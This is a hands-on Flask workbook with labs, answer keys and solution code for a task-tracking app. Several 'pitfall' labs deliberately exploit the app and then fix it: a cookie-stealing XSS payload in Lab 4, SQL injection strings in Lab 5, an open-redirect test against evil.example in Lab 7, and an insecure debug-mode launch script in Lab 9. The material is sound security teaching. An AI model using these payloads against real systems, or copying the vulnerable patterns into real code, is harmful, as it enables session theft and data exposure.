# How to Use This Workbook

This workbook is the practice partner of the main book *Flask Foundations*. Nine labs walk the full build of TaskPilot; two architecture worksheets make you design before you code; three debugging challenges hand you symptoms instead of answers; and the final sections carry the rubrics and the model answers for every checkpoint in the main book. Each lab is written to be completed in 45–90 minutes, and each ends with a verification checklist you either pass or honestly fail — the checklist is the lab's exit gate, not a suggestion.

The grading philosophy is deliberately boring: observable behavior over effort. “I understand routing” earns nothing; `curl -i` printing a 404 for `/tasks/abc` earns the point. Every lab's rubric lists the criteria and the point values up front, so you always know what the score measures. The three Pitfall Trap Labs (Labs 5, 9, and the XSS exercise inside Lab 4) work differently: they hand you a *working* application, ask you to break it in a specific way, observe the consequences, and then fix it properly — because a failure you have caused once is a failure you will recognize twice.

## What you need before Lab 1

- Python 3.10+ installed (`python3 --version`), with `python3 -m venv` available.
- The repository cloned or unpacked; you will work in your own lab directory and compare against the finished `app/` when stuck.
- A terminal, a browser, and — optionally — VS Code with the Python extension (the editor instructions assume it but nothing requires it).
- Roughly ninety minutes for Lab 1; labs are designed so that stopping at a verification gate is always safe.

## The lab map

Table 0.1 — The nine labs and where they sit in the book

| Lab | Topic | Main-book chapter | Estimate |
|---|---|---|---|
| 1 | Environment, first app, verification loop | Ch. 2 | 45–75 min |
| 2 | Routing gym: converters, redirects, methods | Ch. 3 | 60 min |
| 3 | Template inheritance and flash | Ch. 4 | 60 min |
| 4 | Form hardening (+ XSS pitfall exercise) | Ch. 5 | 75 min |
| 5 | Pitfall Trap: SQL injection, then the fix | Ch. 6 | 60 min |
| 6 | Blueprint refactor with route-table proof | Ch. 7 | 75 min |
| 7 | Auth flow and session inspection | Ch. 8 | 75 min |
| 8 | API contract tests | Ch. 9, 10 | 75 min |
| 9 | Pitfall Trap: the debug-mode deployment | Ch. 11 | 60 min |

## The universal lab rubric

Unless a lab says otherwise, score it out of ten: 5 points for the verification checklist (each unpassed item costs its stated fraction), 3 points for process (one change at a time, errors read before guessed, terminal consulted first), 2 points for the written reflection (the lab's final question, answered in two or three sentences). A score of 8+ passes; 6–7 means redo the failed checklist items before the next lab; below 6 means reread the linked chapter section first. The same rubric scales to classroom use — the trainer guide maps it to the workshop schedule.

Table of Contents

Note: This Table of Contents is generated via field codes. To refresh page numbers after editing, right-click the TOC and choose “Update Field”.

# Lab 1 · Environment, First App, and the Verification Loop

Goal (observable): a Flask server answers `GET /` on port 5000 with your own greeting page, and a deliberately wrong `pip install` scenario is diagnosed in under two minutes. Chapter: 2. Estimate: 45–75 minutes.

## Part A — Isolated environment

- Create `~/flask-foundations-lab/` and inside it a virtual environment named `.venv`. Activate it and confirm the prompt shows the environment name.
- Install `flask==3.1.3` and verify with `python -c "import flask; print(flask.__version__)"` printing `3.1.3`.
- Freeze the environment: run `pip freeze` and save the output to `requirements-lab1.txt`. Note which packages appear beyond Flask — these are its direct dependencies (Werkzeug, Jinja2, itsdangerous, click, blinker).
- Create `app.py` with a route at `/` returning an HTML greeting that includes your name, and a second route at `/about` with one sentence about what you want to build.
- Run `python app.py` and visit both routes in the browser.

## Part B — The verification loop

- In a second terminal: `curl -i http://127.0.0.1:5000/` — confirm `HTTP/1.1 200 OK` and your greeting in the body.
- Deliberately deactivate the virtualenv (`deactivate`) and run `python app.py` again. Observe the exact error. Record it verbatim — this is `ModuleNotFoundError`, your first entry in a personal troubleshooting table.
- Reactivate, and break something else on purpose: stop the server with Ctrl+C, then request the URL with the server down. Compare the browser's error with the terminal's silence. Write one sentence on which window told you what.
- Start the server on port 5001 (`app.run(debug=True, port=5001)`) and verify both routes there. Then revert to 5000.

## Verification checklist

- `curl -i` on `/` prints 200 and your greeting; on `/about` prints your sentence. (2 pts)
- `pip freeze` output saved; the five Flask dependencies named in your notes. (1 pt)
- The `ModuleNotFoundError` transcript recorded verbatim in your notes with its fix. (1 pt)
- Port-5001 run verified, then reverted. (1 pt)

## Reflection question

A teammate reports “flask is not installed” on a shared machine where you know it is installed globally. In two or three sentences, state your first two diagnostic steps and why a per-project virtualenv prevents this class of ticket entirely.

# Lab 2 · Routing Gym: Converters, Redirects, and Methods

Goal: build a five-route mini-app that demonstrates converters, 404-before-your-code, redirects with correct codes, and the 405 wall — then predict `flask routes` output before seeing it. Chapter: 3. Estimate: 60 minutes.

## Part A — The five routes

- `GET /` — an index page linking to every other route in this lab.
- `GET /tasks/<int:task_id>` — prints “Task #<id>”; `/tasks/7` works, `/tasks/abc` must 404.
- `GET /tasks/<int:task_id>/edit` — immediately redirects back to the task page with a 302.
- `GET /old-home` — permanent redirect (308) to `/`.
- `POST /tasks/<int:task_id>/rename` — accepts a form field `title` and echoes it; a GET to the same path must return 405.

## Part B — Prove each behavior with curl

- `curl -i .../tasks/7` → 200; `curl -i .../tasks/abc` → 404. Record both status lines.
- `curl -i .../tasks/7/edit` → 302 with `Location: /tasks/7`.
- `curl -i .../old-home` → 308 with `Location: /`.
- `curl -i .../tasks/7/rename` (GET) → 405; then `curl -i -X POST -d "title=New name" .../tasks/7/rename` → 200 echoing the title.
- Run `flask --app app routes` and write down the expected table *before* executing — then diff your prediction against reality and reconcile any difference.

## Verification checklist

- All five curl transcripts recorded with the expected status codes. (3 pts)
- The 404 for `/tasks/abc` explained in one sentence naming the converter. (1 pt)
- Your predicted route table matched `flask routes` output, or the mismatch explained. (1 pt)

## Reflection question

Why does the 308 redirect preserve the method while 302 does not, and which one would you choose for a moved API endpoint? Answer in three sentences with one concrete client example.

# Lab 3 · Template Inheritance, Auto-Escaping, and Flash

Goal: one base layout extended by two pages, an XSS demo that proves auto-escaping, and flash messages that survive exactly one redirect. Chapter: 4. Estimate: 60 minutes.

## Part A — The skeleton

- Create `templates/base.html` with a top bar, a flash-message area (`get_flashed_messages(with_categories=true)`), a footer, and `{% block content %}`.
- Create `templates/list.html` extending the base: it receives `tasks` (a list of dicts with `title`, `status`) and renders them with a badge class per status.
- Create `templates/new.html` extending the base: a form posting `title` and `status` to `/new`.
- Wire three views: `/` renders the list; `GET /new` renders the form; `POST /new` flashes success or error and redirects to `/`.

## Part B — The escaping and flash proofs

- Add a sample task titled `<script>alert('xss')</script>` to the list data. Visit the page: the script must appear as harmless text. View source and record the escaped entities.
- Add `| safe` to the title output, observe the alert firing, then remove it and write one sentence on when `| safe` is ever acceptable.
- Submit the form with a valid task: confirm the success flash renders once on `/`, then refresh and confirm it is gone.
- Submit an empty title: confirm the error flash renders on `/` after the redirect, and that your input (whatever you typed) was not preserved. Note the UX gap — Lab 4 fixes it.

## Verification checklist

- Both pages extend the base (no duplicated skeletons) and the badge classes match status values. (2 pts)
- Escaped-source transcript recorded; `| safe` danger demonstrated and reverted. (2 pts)
- Flash behaviors observed: once-only success, error after redirect, non-preserved input noted. (1 pt)

## Reflection question

Your teammate proposes building HTML with f-strings “just for the small pages.” Give two concrete failure modes this invites, citing what Jinja does automatically.

# Lab 4 · Form Hardening: Validation, PRG, and the XSS Pitfall Exercise

Goal: turn Lab 3's naive form into a hardened one — server-side validation with preserved input, Post/Redirect/Get proven with curl, and a deliberate XSS bypass exercise. Chapter: 5. Estimate: 75 minutes.

## Part A — The validator

- Write `_validate_task_form()` returning `(data, errors)` with these rules: title required, 1–120 chars after `.strip()`; status in `{todo, doing, done}`; priority an int in 1–3; due date empty or `YYYY-MM-DD` via `datetime.strptime`.
- Re-render the form on errors with the submitted values preserved (pass `data` back into the template).
- On success: flash, redirect to `/` (Post/Redirect/Get).
- Prove server-side enforcement: `curl -i -X POST -d "title=&status=archived" http://127.0.0.1:5000/new` must return the form page with both error messages — no browser involved.
- Prove PRG: submit a valid task via curl (`-i`), observe the 302 and its `Location`, then GET the target page. Refresh it twice — no duplicate task, no stuck flash.

## Part B — Pitfall exercise: the XSS bypass (break it, then fix it)

- In your list template, add a second output for the task's `details` field rendered with `| safe` (the pitfall).
- Create a task whose details contain `<script>fetch('http://127.0.0.1:5000/steal?c='+document.cookie)</script>` and visit the list page with the browser console open. Observe the request fire — the attack works, localhost port closed or not, the mechanism is proven.
- Fix it properly: remove `| safe`. Verify the payload renders as text. Then add a test to a growing `test_lab4.py` asserting the escaped entity appears in the response for a scripted payload.
- Write the rule you will follow for `| safe` from now on, in one sentence, in your notes file.

## Verification checklist

- All four validation rules enforced server-side, each proven by curl transcript. (2 pts)
- Error re-render preserves input (type a long invalid title, see it still there). (1 pt)
- PRG proven: 302 + Location + refresh-safety. (1 pt)
- XSS bypass demonstrated, fixed, and pinned by a test that would fail if `| safe` returned. (1 pt)

## Reflection question

Explain to a product manager why the browser's `required` attribute does not remove the need for server-side validation. Use the curl proof as your example.

# Lab 5 · Pitfall Trap: SQL Injection, Then the Fix

Goal: build the vulnerable query on purpose, exploit it against a seeded SQLite database, then fix it with one line and pin the fix with a test. Chapter: 6. Estimate: 60 minutes. Safety: do all of this inside the lab directory; never against any real system.

## Part A — Build the vulnerable version

- Initialize a lab database with the TaskPilot schema (`flask --app taskpilot init-db --seed` inside a copy of `app/`, or recreate a two-table version with your own `schema.sql`).
- Write a search endpoint `/search?q=...` that builds SQL by f-string: `f"SELECT title, status FROM task WHERE title LIKE '%{q}%'"` — the vulnerability.
- Prove it works normally: `curl .../search?q=onboarding` returns matching rows.

## Part B — Exploit, then fix

- Exploit 1 (exfiltration): request `?q=%' OR '1'='1` (URL-encoded `' OR '1'='1`). Observe *every* row returned regardless of ownership — write down which seeded tasks you should not have seen.
- Exploit 2 (logic break): request a payload that closes the LIKE and appends `OR 1=1 --`. Record the behavior difference from Exploit 1.
- Fix: replace the f-string with a parameterised query (`WHERE title LIKE ?`, params `('%' + q + '%',)`). Re-run both exploit requests — both now return literal-string matches (likely none). Record the fix diff.
- Pin it: add a test that posts the exploit string and asserts it is treated as a literal search term (zero results, not all results).

## Verification checklist

- Vulnerable endpoint demonstrated working normally first. (1 pt)
- Both exploit transcripts recorded with the rows that should have been invisible. (2 pts)
- Parameterised fix applied; both exploits now harmless; diff recorded. (1 pt)
- Regression test added and passing. (1 pt)

## Reflection question

The fix cost one line. Explain why “we'll sanitize input instead” is the weaker defense — name the property parameterisation has that sanitization lacks.

# Lab 6 · Blueprint Refactor, with the Route Table as Proof

Goal: convert the flat lab app into the factory + blueprints shape, proving behavioral equivalence at every step with the route table and the test suite. Chapter: 7. Estimate: 75 minutes.

## Part A — The refactor

- Create the package: `taskpilot/__init__.py` with `create_app(test_config=None)` accepting the same defaults as the reference app (secret key, database path under `instance/`).
- Move routes into `tasks.py` as `bp = Blueprint("tasks", __name__)`; move nothing else yet. Register inside the factory.
- Split auth-style routes (register/login if you have them) into `auth.py` with `url_prefix="/auth"`.
- Create `db.py` with `get_db`/`close_db`/`init_db` and the `init-db` CLI command; register teardown and the command in the factory.
- Run your Lab 2–5 curl transcripts again, verbatim. Every status code must match the pre-refactor run — that is the proof the refactor changed structure, not behavior.

## Part B — Prove the factory

- Write `test_factory.py` with the three tests from the reference app: returns a Flask instance, test config overrides the database path, instance directory is created.
- Run `pytest` (you should have at least four tests passing: the three factory tests plus one end-to-end from Lab 4's XSS pin).
- Break it on purpose: register a second blueprint with a duplicate endpoint name and observe `url_for`'s BuildError. Fix with namespacing (`tasks.index`). Record the error and fix.
- Run `flask --app taskpilot routes` and confirm the prefixed endpoints appear (`auth.login`, `tasks.index`, …).

## Verification checklist

- Route table after refactor matches the pre-refactor behavior for all Lab 2–5 curl transcripts. (2 pts)
- Factory tests pass and the temporary-database override is demonstrated. (1 pt)
- Duplicate-endpoint BuildError observed, explained, and fixed with namespacing. (1 pt)
- `instance/` holds the database; `git status` (if using git) shows it ignored. (1 pt)

## Reflection question

Your teammate argues blueprints are “extra ceremony for a small app.” Name the two concrete capabilities the factory+blueprint shape bought you in this lab that the flat app could not provide.

# Lab 7 · Auth Flow: Hashes, Sessions, and the Open-Redirect Guard

Goal: implement register/login/logout against the seeded database, inspect the real session cookie, and block the open redirect — all pinned by tests. Chapter: 8. Estimate: 75 minutes.

## Part A — The three endpoints

- Implement `auth/register` with the reference validation (username 3–32 from `[A-Za-z0-9_.-]`, password ≥ 8) and `generate_password_hash`. Prove the hash is stored: query the table and record a hash prefix (`pbkdf2:` or `scrypt:`), never the plaintext.
- Implement `auth/login` with `check_password_hash`, `session.clear()` before setting `user_id`, and a flash on failure. Prove the generic error: wrong password and unknown user produce the identical message.
- Implement POST-only `auth/logout` with `session.clear()` and a redirect. Prove a GET returns 405.
- Protect the dashboard with `login_required` and prove the anonymous redirect carries `next=/`.

## Part B — Inspect and defend

- Log in in the browser, open DevTools → Application → Cookies, and record the `session` cookie's name and value shape (it is readable base64 — decode it with `python -c "import base64; print(base64.urlsafe_b64decode('...'))"` and observe the payload).
- Tamper: change one character of the cookie value in DevTools and refresh. Record Flask's response (treated as anonymous).
- Add `_safe_next` and the double-slash guard; prove with `curl -i -X POST ".../auth/login?next=//evil.example" -d "username=demo&password=demo-pass-123"` that the redirect target is `/`, not the foreign host.
- Pin both defenses in tests: `test_login_redirect_rejects_open_redirect` and a hash-never-plaintext assertion (adapt from the reference suite).

## Verification checklist

- Register/login/logout transcripts with correct status codes and flashes. (2 pts)
- Hash prefix recorded from the database; plaintext never present. (1 pt)
- Cookie decoded, tamper attempt recorded, session treated as cleared. (1 pt)
- Open-redirect transcript shows `/` as the target; both tests passing. (1 pt)

## Reflection question

Why is the session cookie readable-but-untamperable an acceptable design for TaskPilot, and what must never be placed inside it? Name the single source of truth the app uses instead.

# Lab 8 · API Contract Tests

Goal: build `/api/v1` to the reference contract and write the tests that make the contract executable. Chapters: 9–10. Estimate: 75 minutes.

## Part A — Build to the contract

- Implement `GET /api/v1/health`, `GET /api/v1/tasks` (with the status filter and 400 on unknown values), `POST /api/v1/tasks` (201 + `Location` + created task; 400 shapes for bad JSON and bad fields; 401 when unauthenticated), `PATCH` and `DELETE` with ownership-404 semantics.
- Wire the global JSON error handler for `/api/*` paths (adapt from the reference factory) so a framework 404 on `/api/v1/nope` still returns `{"error": {"code": 404, "message": ...}}`.
- Walk the whole contract with curl from an authenticated session (browser login, copy the cookie, or use the test client). Record one transcript per contract row.

## Part B — Make the contract executable

- Write `tests/test_api.py` covering: health shape; 401 JSON; 201 with Location; 400 for missing title; 400 for unknown status; ownership 404 on patch and delete; 204 with empty body; foreign-task invisibility in the list.
- Add one parametrized test for invalid status values (including the `"DONE"` case-sensitivity trap).
- Add the security-headers test from the reference suite (`test_security.py`) and confirm all four headers on a real response.
- Run the full suite; record the count and the runtime.

## Verification checklist

- Every contract row of Table 9.1 demonstrated by curl transcript. (2 pts)
- Test list matches the eight behaviors named above, all passing. (2 pts)
- Parametrized status test includes the case-sensitivity case and passes. (1 pt)

## Reflection question

A client team reports “your API returned HTML when we sent a bad request.” Name the mechanism they hit and the factory-level fix this lab implemented.

# Lab 9 · Pitfall Trap: The Debug-Mode Deployment

Goal: audit a deliberately broken “release configuration,” find every line that must change before shipping, and produce the corrected launch. Chapter: 11. Estimate: 60 minutes. This lab is written from a fictional sample scenario; the broken config is provided below.

## Part A — Audit the broken release

A teammate hands you this launch script for the staging server (fictional sample config):

```
# launch.sh — DO NOT RUN; audit only
export FLASK_DEBUG=1
export SECRET_KEY="changeme123"
pip install flask
flask --app taskpilot run --host 0.0.0.0 --port 80
# database: reusing the developer's instance/taskpilot.sqlite (copied up)
# backups: "we have git"
```

- Find every fault. The expected list has at least six: the debugger flag (remote code execution), the committed secret (session forgery by anyone with repo access), the dev server as the production server, port 80 without TLS and without a proxy, a database copied from a developer machine (sample data leaking into staging, plus path assumptions), and the absent backup story.
- For each fault, name the consequence in one sentence and the corrected practice in one sentence (cite the chapter).

## Part B — Write the corrected launch

- Write the corrected `launch.sh`: generated secret from the environment, gunicorn with 4 workers binding a private port, the factory call string, and a comment naming where TLS terminates.
- Write the backup command for this deployment (`VACUUM INTO` with a dated filename) and one sentence describing the restore rehearsal you would schedule.
- Run the corrected launch locally (gunicorn on 127.0.0.1:8000) and verify `/api/v1/health` plus one authenticated request.
- Prove the debugger is gone: request a deliberately broken route and confirm the response is the error page, not a traceback console.

## Verification checklist

- At least six faults identified with consequence + correction each. (2 pts)
- Corrected launch script passes local gunicorn verification. (1 pt)
- Backup command written and the restore rehearsal described. (1 pt)
- Error page (not traceback) proven on a broken route. (1 pt)

## Reflection question

Which single fault from Part A is the most dangerous, and why do the other five not matter if it ships? Defend the ranking in three sentences.

# Worksheet A · TaskPilot Architecture Review

Complete this worksheet *from memory* after Chapter 7, then check against `app/` and Figure 7.2. Fill every cell; “I'd look it up” is not an answer until the second pass.

Table W-A.1 — Architecture review worksheet

| Question | Your answer | Check against |
|---|---|---|
| Which function builds the app, and what does its argument override? |  | taskpilot/__init__.py |
| Name the three blueprints, their prefixes, and one route each. |  | flask routes |
| Where is the DB connection opened, stored, and closed — and what guarantees the close? |  | db.py |
| Which hook loads g.user, and which hook stamps security headers? |  | auth.py, __init__.py |
| What does the 500 handler return for an /api/* path vs a browser path? |  | tests/test_security.py |
| Where do secrets live in dev vs production? |  | Ch. 11 Table 11.1 |

# Worksheet B · URL Scheme Design (Capstone Prep)

Your capstone adds comments to tasks. Design the URLs *before* writing routes, applying Chapter 3's interface rules and the placement rubric of Chapter 7. Then compare with the workbook answer key's sample scheme.

Table W-B.1 — URL scheme worksheet (sample scheme in Answer Key C)

| Decision | Your design | Rule you applied |
|---|---|---|
| List comments for task 7 |  |  |
| Add a comment to task 7 |  |  |
| Delete comment 3 on task 7 |  |  |
| API: list / create / delete equivalents |  |  |
| Status codes for create/delete |  |  |
| Ownership rule for comment deletion |  |  |

# Debugging Challenges

Each challenge gives the symptom only. Diagnose with the Chapter 13 method (traceback first, one hypothesis, one change), write the fix, and then compare with the answer key. Fifteen minutes each; the skill is the method, not the speed.

## Challenge D1 — The cluster of failures

Symptom: after a refactor, 13 of 48 tests fail. The tracebacks all end `NameError: name 'g' is not defined`, from deep inside `tasks.py`'s `create()` view — a file that worked yesterday. The author says “the tests are broken, the app runs fine in the browser.” Diagnose: which single cause explains all thirteen, what is the fix, and why does the browser path still work while tests fail?

## Challenge D2 — The duplicate that never duplicates

Symptom: a test asserts that registering the same username twice shows “already registered” — but the second response is a redirect to the dashboard, and the manual browser flow *does* show the error. The test's first line calls `auth.register(username="demo")` and its second calls it again. Diagnose the state leaking between the two calls and write the one-line test fix.

## Challenge D3 — The insert that vanishes

Symptom: “creating a task works (no error, redirect, flash)” but the dashboard never shows it; restarting the app changes nothing. The view code reads `db.execute("INSERT INTO task ...")` followed by `return redirect(...)`. Diagnose, fix, and name the layer that was skipped.

# Assessment Rubrics

## Lab rubric (already summarized per lab)

Table R.1 — The universal rubric

| Criterion | Weight | Evidence the grader looks for |
|---|---|---|
| Verification checklist | 5 | Transcripts, test output, and expected status codes — not narration |
| Process discipline | 3 | One change at a time; errors read before guessed; environment checks first |
| Written reflection | 2 | Two–three sentences that name mechanisms, not feelings |

## Checkpoint grading guide (for trainers and study groups)

Each main-book checkpoint question is worth full credit when the answer names the mechanism and one consequence. Example: “Converters constrain segments; `<int:task_id>` rejects `/tasks/abc` at the router, producing 404 before the view runs” — mechanism (converter rejection) plus consequence (no view execution) — full credit. Answers naming only the fact (“it 404s”) earn half. The model answers in Answer Keys A–C follow exactly this two-part shape, and the workshop's checks for understanding use the same bar.

## Capstone assessment (post-course)

The capstone — adding comments to TaskPilot through the full loop — is graded on five bands: schema and migration correctness (2), server-side validation with allow-lists (2), API fields with contract tests (2), ownership predicate on every new query (2), and a green suite with at least four new tests (2). Ten points, no partial bands without evidence: a working feature without tests caps at 8, tests without the ownership predicate caps at 6. The bands deliberately mirror the production-readiness ladder from Chapter 12 — the capstone is the ladder, climbed once more, on your own.

# Answer Key A · Checkpoints for Chapters 1–3

## Chapter 1 — Why Flask

1. The cycle in one sentence, five stages: the browser sends an HTTP request (method, path, headers, optional body); Flask's router matches the path to a declared route; the view function runs (auth, validation, data); a template or JSON structure is built; Flask wraps the result in an HTTP response with a status code and headers. Consequence of naming all five: you know exactly where any bug lives before opening a file.

2. Flask's core does three jobs — URL routing, request/response objects, and safe template rendering via Jinja. It deliberately omits a database layer, a user system, and an admin/asset pipeline; consequences: you choose (and therefore understand) every other layer, and nothing stops you from doing it wrong, which is why the book teaches the conventions.

3. Route vs view vs endpoint: the route is the declared binding of a URL pattern (+ methods) to code; the view is the function that runs; the endpoint is the *name* Flask gives that binding, which `url_for` uses to build URLs — `tasks.edit` names the binding that handles `/tasks/<int:task_id>/edit`.

## Chapter 2 — Setup

1. A virtual environment isolates a project's Python interpreter and installed packages from every other project and the system. `python3 -m venv .venv` creates it; activation puts it first on the PATH so `python` and `pip` resolve inside it.

2. `debug=True` (1) auto-reloads on source changes, (2) shows interactive tracebacks in the browser, (3) exposes a console on those traceback pages where anyone who can reach the page can execute code — the third is fatal in production because the network, not your intention, decides who is “reachable”.

3. Pins make builds reproducible across machines and time (a build from next month matches today's). They live in `app/requirements.txt` (runtime, `flask==3.1.3`) and `app/requirements-dev.txt` (adds `pytest==9.0.2`); the portal side pins via its committed lockfile.

## Chapter 3 — Routing

1. The converter guarantees the type and shape: `<int:task_id>` matches digits only, so `/tasks/abc` fails at the router and returns 404 — your view never runs, which is also why a converter typo can look like a missing record.

2. Deletes accept POST only because GETs are triggered by things you do not control — crawlers, link previews, prefetchers — and a GET-able delete is an accidental (or forged-link) data loss waiting to happen; POST must be deliberately requested, which is the first defense line before CSRF tokens.

3. `url_for` builds URLs from endpoint names: (a) it survives mount prefixes and route renames because the name is stable; (b) it URL-escapes values so special characters cannot corrupt the link; and a stale endpoint name fails loudly instead of producing a dead link.

# Answer Key B · Checkpoints for Chapters 4–6

## Chapter 4 — Templates

1. Auto-escaping HTML-escapes every `{{ }}` output (less-than, greater-than, ampersand, quotes) so user data renders as text, not markup — protecting against XSS from template output. The sanctioned bypass is the `| safe` filter, acceptable only on markup you generated from trusted parts.

2. Flashes live in the signed session, so they survive the Post/Redirect/Get redirect; `get_flashed_messages` consumes them on first display — the second render shows nothing, which is why refresh after success is calm.

3. Inheritance centralizes the `<head>`/stylesheet link, the navigation bar, the flash area, and the footer — one place to change each instead of fifteen copies, which is why a nav change is a one-file diff.

## Chapter 5 — Forms

1. Form fields arrive on `request.form`, query-string parameters on `request.args`, and a JSON body through `request.get_json()` (`silent=True` to receive `None` on bad JSON instead of an exception).

2. After a successful POST, redirect to a GET page: the browser re-requests as GET, history holds no POST, so refresh and back cannot replay the write; the flash message confirms the action once.

3. Because the network carries arbitrary bytes: curl, scripts, and proxies do not execute HTML attributes, so `required`/`maxlength` are UX hints; the server re-checks everything — the curl proof (`-d "title=&status=archived"` returning error messages) is the demonstration.

## Chapter 6 — Data

1. `row_factory = sqlite3.Row` makes rows subscriptable by name and convertible with `dict(row)`; the templates' `task['title']` and the API's `jsonify(dict(row))` both depend on it — without it you get bare tuples and confusing Jinja behavior.

2. Foreign-key enforcement is *per connection* and off by default in SQLite; the `PRAGMA foreign_keys = ON` on every `get_db()` connection is what makes `ON DELETE CASCADE` real instead of decorative.

3. Replace string-built SQL with placeholders: `db.execute("... WHERE owner_id = ?", (user_id,))` — data travels in a separate channel from code, so input can never be parsed as SQL logic; the vulnerability removed is injection (exfiltration via `OR 1=1`, destruction via stacked payloads).

# Answer Key C · Checkpoints for Chapters 7–15

## Chapter 7 — Structure

1. The factory accepts `test_config` so each test builds a fully configured app — temporary database, known secret, `TESTING=True` — without mutating a shared global; isolation is what makes order-independent, parallel-safe tests possible.

2. `instance/` holds runtime state: the SQLite file and the optional local `config.py` that overrides defaults. Never source code, never committed — recreating state must always be possible via `init-db --seed`.

3. Imports sit inside `create_app()` because the blueprint modules import Flask primitives (not the app), and the factory imports them only after `app` exists — dissolving the circular-import cycle that module-level imports create.

## Chapter 8 — Auth

1. Hash rather than encrypt because storage must be one-way: a leak yields salted, deliberately slow hashes an attacker must brute-force, while encryption would be reversible with the key. The salt makes each hash unique, defeating precomputed rainbow tables.

2. The user can *read* the cookie (it is base64, not encrypted) but cannot *modify* it: any change invalidates the signature and Flask treats the session as empty. TaskPilot stores only `user_id`; the database remains the single source of truth for everything else.

3. The rule: accept only targets starting with `/` that do not start with `//` (protocol-relative). `?next=//evil.example` fails both tests and falls back to `url_for("tasks.index")` — pinned by `test_login_redirect_rejects_open_redirect`.

## Chapter 9 — API

1. The versioned prefix lets the contract evolve without silently breaking clients; clients check compatibility via the health endpoint's `apiVersion` field before relying on v1 semantics.

2. 404 (not 403) for foreign resources avoids confirming existence — the response is identical whether the id is missing or owned by someone else, which denies enumerators a signal.

3. A 201 carries a `Location` header naming the created resource, so clients do not reconstruct URLs (and do not break when the URL scheme evolves); the body carries the created representation.

## Chapter 10 — Testing

1. Own app + own temporary database per test removes shared state: no test sees another's writes, order cannot create false passes, and a failing test names *its own* cause rather than the previous test's side effects.

2. `yield` marks the fixture's hand-off: everything before runs at setup, everything after runs at teardown when the test finishes — pytest executes the post-yield lines even when the test fails, which is why the temporary directories never leak.

3. Unit (factory config, db helpers — pure logic, no HTTP); integration (auth, tasks, API, headers — full request cycle over a real SQLite); end-to-end (the portal's Playwright smoke — real browser, CI gate).

## Chapter 11 — Deployment

1. Debug mode reloads, shows tracebacks, and exposes a code-executing console; the console is fatal in production because reachability is a network property — one exposed port makes the debugger anyone's shell.

2. gunicorn imports `taskpilot`, calls `create_app()`, and uses the returned configured app as the WSGI callable per worker; it demonstrates that the factory has no test/global state and that configuration is an argument, not an import side effect.

3. Move off SQLite when multiple servers must write concurrently (file-level write locking serializes writers) or when you need server-side capabilities — access control, point-in-time recovery, advanced types — that the file format cannot provide.

## Chapter 12 — Capstone

1. The ladder: (1) runs locally, (2) tests define behavior, (3) secrets and errors handled, (4) hardened headers + backups + logging, (5) a CI gate deploys only what passes. TaskPilot ends on rung five.

2. Agents are reliable when the codebase has an oracle (the suite), visible contracts (route table, error shape), and clear boundaries to imitate; they are dangerous when inventing validation rules, hallucinating APIs, or tempting you into string-built SQL — review plus tests neutralize exactly those.

3. The clean domain model (a task as a small, named set of fields with explicit states) let the sandbox swap SQLite-for-IndexedDB while reusing routes, validation, and state names — storage was a swappable detail because the model came first.

## Chapter 13 — Debugging

1. Read from the bottom: the exception line states type and message; then the innermost frame (where it broke), its caller (what data arrived), and the first frame in your code (where wrong input originated).

2. One hypothesis gets one change and one observation before the next — preventing shotgun edits that introduce new bugs mid-diagnosis and destroy your ability to attribute the fix.

3. In cost order: labeled `print()` (fast, honest, disposable), the interactive debugger/editor breakpoints (freeze and inspect), and the minimal reproduction as a test (shareable, permanent, becomes the regression pin).

## Chapter 14 — Ecosystem

1. Triggers phrased as observed conditions force adoption decisions to cite evidence (a measured slow endpoint, not “someday”) — preventing fashion-driven dependency growth and making the decision reviewable.

2. Is the problem real yet; is the package maintained and licensed; does it fit Flask's grain; what does it add to the attack surface; can my tests hold it accountable.

3. Pin and lock (pinned requirements; committed lockfile); audit on schedule (`pip-audit`, `npm audit` in CI); upgrade on purpose (dedicated change, changelog, suite green). The repo demonstrates all three: pins in `requirements*.txt`, the portal's lockfile, and the audit scripts in CI.

## Chapter 15 — Internals

1. WSGI: the server invokes the application once per request as `application(environ, start_response)` and consumes the returned body iterable; gunicorn's `"taskpilot:create_app()"` names the callable whose returned object satisfies exactly that contract.

2. The application context (`current_app`) and request context (`request`, `g`) are pushed per request and popped on completion; `close_db` is a teardown function that depends on that guarantee — even exceptions unwind through it.

3. Werkzeug owns request/response objects, routing, and password hashing; itsdangerous signs the session cookie; click powers the CLI (`flask routes`, `init-db`).

## Worksheet B sample scheme (for comparison)

One defensible scheme: `GET /tasks/7/comments` (list), `POST /tasks/7/comments` (create; 201 + Location), `POST /tasks/<int:task_id>/comments/<int:comment_id>/delete` (HTML delete; ownership = comment author or task owner), API equivalents `GET/POST /api/v1/tasks/7/comments`, `DELETE /api/v1/comments/<id>`; 201 with Location on create, 204 on delete, 404 for foreign comments. Applied rules: nouns for resources, POST for writes, one nesting level, status-code table before implementation.

# Worked Solutions — Key Code Per Lab

Condensed solutions for each lab's core deliverable. They are deliberately skeletal: the surrounding steps, transcripts, and reflections remain yours. Where a fuller version exists, the reference file in `app/` is named.

## Lab 1 — app.py

```
from flask import Flask
 
app = Flask(__name__)
 
 
@app.route("/")
def index():
    return "<h1>Hello — your name here</h1>"
 
 
@app.route("/about")
def about():
    return "<p>Building TaskPilot-style task tracking for my team.</p>"
 
 
if __name__ == "__main__":
    app.run(debug=True)
```

## Lab 2 — the five routes

```
@app.route("/tasks/<int:task_id>")
def show_task(task_id):
    return f"<h1>Task #{task_id}</h1>"
 
 
@app.route("/tasks/<int:task_id>/edit")
def edit_task(task_id):
    return redirect(url_for("show_task", task_id=task_id))
 
 
@app.route("/old-home")
def old_home():
    return redirect(url_for("index"), code=308)
 
 
@app.route("/tasks/<int:task_id>/rename", methods=["POST"])
def rename_task(task_id):
    title = request.form.get("title", "")
    return f"Renamed task {task_id} to: {title}"
```

## Lab 3 — base.html flash area

```
{% with messages = get_flashed_messages(with_categories=true) %}
  <ul class="flashes">
    {% for category, message in messages %}
      <li class="flash flash-{{ category }}">{{ message }}</li>
    {% endfor %}
  </ul>
{% endwith %}
```

## Lab 4 — the validator and the PRG success path

```
def _validate_task_form():
    errors, data = [], {}
    title = (request.form.get("title") or "").strip()
    if not title:
        errors.append("A task title is required.")
    elif len(title) > 120:
        errors.append("Keep the title under 120 characters.")
    data["title"] = title
    status = request.form.get("status", "todo")
    if status not in ("todo", "doing", "done"):
        errors.append("Status must be todo, doing, or done.")
    data["status"] = status
    return data, errors
 
 
@app.route("/new", methods=["GET", "POST"])
def new_task():
    if request.method == "POST":
        data, errors = _validate_task_form()
        if errors:
            for message in errors:
                flash(message, "error")
            return render_template("new.html", task=data)   # preserved input
        flash("Task created.", "success")
